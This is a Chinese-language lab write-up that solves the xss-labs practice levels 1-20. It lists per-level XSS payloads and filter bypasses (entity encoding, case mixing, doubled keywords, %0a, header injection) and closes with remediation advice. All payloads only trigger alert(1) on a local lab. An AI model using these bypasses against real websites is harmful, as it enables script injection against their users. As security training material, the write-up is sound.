# xss-labs level1-20

# 环境

xss-labs 靶场（小皮面板部署），地址 http://127.0.0.1/xss/level1.php，共 20 关，
每关一个 levelN.php 页面，目标都是触发 `alert(1)`（或任意弹窗）。
难度切换不需要 Cookie，直接换文件访问。

# 请求

绝大多数关卡是 GET 提交，payload 放在 `keyword`（或 `name`）参数里；
level11-13 的注入点在请求头（Referer / User-Agent / Cookie），需要用 Burp 改头：

```http
GET /xss/levelN.php?keyword=<payload> HTTP/1.1
Host: 127.0.0.1
```

注意各关回显位置不同：有的拼在 `<h2>` 正文里，有的拼在 `<input value="...">`
属性里，有的拼在 `<a href="...">` 里——先看源码确认上下文再决定闭合方式。

# Payload
```
#level1
<script>alert(1)</script>
#→ name 参数原样拼进 <h2> 正文，零防护直接弹

#level2
"><script>alert(1)</script>
#→ 输入被拼进 <input value="...">，先用 "> 闭合属性和标签，再注入 script

#level3
"><script>alert(1)</script>       #看似闭合了，但并没有拼进去
1' alert(1)            #发现是单引号闭合
'><script>alert(1)</script>     #发现大小于号被编码了
1' onclick='alert(1)            #直接将事件拼接进去
#→ value 用单引号包裹且 htmlspecialchars 转义了 <>，标签注入走不通；改打事件属性，把 onclick 拼进 value 里

#level4
1" onmouseover="alert(1)
#→ 与 level3 同款上下文，双引号闭合；服务端会把 <> 删掉，所以不注入标签、纯事件属性触发

#level5
"><script>alert(1)</script>     #即使闭合也会被转义
"><a href=javascript:alert(1)>点击</a>
#→ 服务端把 <script 换成 <scr_ipt、on 开头的事件也加下划线，标签和事件两条路都被堵；换 javascript: 伪协议的 a 链接，点击触发

#level6
"><scRipt>alert(1)</Script>
#→ level5 的替换是大小写敏感的，混写大小写即可绕过

#level7
"><scrscriptipt>alert(1)</scrscriptipt>        #双写绕过
#→ 服务端不分大小写直接删除 script 字样；双写 scrscriptipt 删完中间正好拼回 script

#level8
&#x6a;&#x61;&#x76;&#x61;&#x73;&#x63;&#x72;&#x69;&#x70;&#x74;&#x3a;&#x61;&#x6c;&#x65;&#x72;&#x74;&#x28;&#x31;&#x29;      #html编码绕过
#→ 输入被拼进 <a href='...'> 友情链接，script 关键字被过滤；把 javascript:alert(1) 整体写成 HTML 实体，服务端不认、浏览器解析 href 时自动解码还原执行

#level9
javascript:alert(1)                #字符过滤加链接不合法
javascript:alert(1)//http://       #发现将协议放在任何位置都绕过检测
&#x6a;&#x61;&#x76;&#x61;&#x73;&#x63;&#x72;&#x69;&#x70;&#x74;&#x3a;&#x61;&#x6c;&#x65;&#x72;&#x74;&#x28;&#x31;&#x29;//http://       #用html编码绕过转义
#→ 在 level8 基础上多了"必须包含合法链接"的校验（ strpos 查 http:// ）；把 http:// 拼在 payload 末尾当注释骗过校验，主体再用 HTML 实体编码绕关键字过滤

#level10
1" type="text" onmouseover="alert(1)          #找到隐藏参数，去掉隐藏，触发on事件
#→ 页面源码里有三个隐藏 input（t_link/t_history/t_sort），其中 t_sort 接收 keyword 参数的值；用 " 闭合 value、type="text" 去掉 hidden，再拼 onmouseover 触发（原稿写的 Referer 是 level11 的注入点）

#level11
Referer: " type="text" onmouseover="alert(1)
#→ 隐藏 input t_ref 回显 Referer 请求头，Burp 改 Referer 注入，手法同 level10

#level12
User-Agent:" type="text" onmouseover="alert(1)  
#→ 隐藏 input t_ua 回显 User-Agent，改 UA 头注入

#level13
cookie:" type="text" onmouseover="alert(1)  
#→ 隐藏 input t_cook 回显 Cookie，改 Cookie 头注入

#level14
网站挂掉了跳过
#→ 原题依赖外部 exif 查看网站的 iframe，站点已失效，跳过

#level15
http://xss-labs/level15.php?src=%27level1.php?name=%3Cimg%20src=1%20alert(1)%3E%27
#→ 页面用 AngularJS 的 ng-include 引入 src 指向的页面；让 src 指向 level1 并自带一个 img XSS，嵌套触发

#level16
<script>alert(1)</script>             #script 关键字直接被替换，失效
<img src=x onerror=alert(1)>          #空格会被实体编码，失效
<imgscriptsrc=1scriptonerror=alert(1)>      #script虽然会被替换，但属性粘在一起无法解析，失效
<img%0Asrc=1%0Aonerror=alert(1)>       #用url编码%0a绕过  
#→ 服务端把 script 关键字和空格都替换掉；%0a（换行符）既不是空格不被替换，又能在 HTML 里合法分隔属性，成功触发

#level17
http://xss-labs/level17.php?arg01=a&arg02=b%20onclick=alert(1)       
#将源码中的xsf01.swf改成index.php使其正常访问。在源码里找出传递参数，并且是拼接在embed标签中src参数
#→ arg01/arg02 拼进 <embed> 的属性，用 %20（空格）+onclick 拼进标签属性触发

#level18
http://xss-labs/level18.php?arg01=a&arg02=b%20onclick=alert(1)  #与17一致

#level19和20
都是基于flash的xss，除非考古已经没有价值了
```

# 关键响应
```text
每关注入成功 → 页面弹窗 alert(1)（或点击/悬停后弹窗）
被过滤的关卡 → 页面无弹窗，回显内容被替换/删除/编码（如 <scr_ipt、o_n、&nbsp;）
level3/8/9   → 提交含 <script 的 payload 无弹窗，源码里看到 &lt;script 实体
level10-13   → Burp 改包提交后，悬停注入产生的文本框触发弹窗
```

# 总结

- xss-labs 全 20 关的考点地图：1-2 闭合注入基础；3-4 标签被编码/删除后**改打事件属性**；5-6 黑名单替换与大小写；7 黑名单删除与双写；8-9 **HTML 实体编码**绕关键字（浏览器解析 href 时自动解码）；10-13 **隐藏参数与请求头注入**（keyword/Referer/UA/Cookie 都可能被回显）；15 AngularJS ng-include 嵌套；16 空格过滤用 **%0a 换行**绕过；17-18 embed 属性注入；19-20 flash 考古题。
- 通用方法论：先看页面源码确认**回显位置和上下文**（正文/属性值/href/隐藏 input），再决定闭合方式；被过滤时看回显变成什么样，推断过滤规则（替换、删除、编码）再对症绕过。
- 绕过三板斧贯穿全关：**大小写混淆、双写拼回、HTML 实体编码**；事件属性和伪协议是标签被堵后的标准出口。
- 与 DVWA 的呼应：xss-labs 的 5-7 关 ≈ DVWA 反射型的过滤演进，8-9 关的实体编码是 DVWA 没覆盖的考点。

# 修复建议

1. **输出编码（根本修复）**：所有回显点统一 `htmlspecialchars(..., ENT_QUOTES, 'UTF-8')`——level3 那种"只编码一处"或"漏编码引号"都是半吊子修复。
2. **不要用黑名单过滤**：替换/删除 script、on、空格（level5-7、16）全部被绕，白名单校验才是正路。
3. **伪协议与链接校验**：a 的 href 只允许 http/https 白名单协议，且校验要在解码后进行（防实体编码绕过）。
4. **隐藏字段不等于安全**：t_sort/t_ref/t_ua/t_cook 回显请求头数据同样要编码——回显点不看出处，只看是否进了 HTML。
5. **HttpOnly + CSP**：会话 Cookie 加 HttpOnly，`script-src 'self'` 禁内联脚本，纵深防御。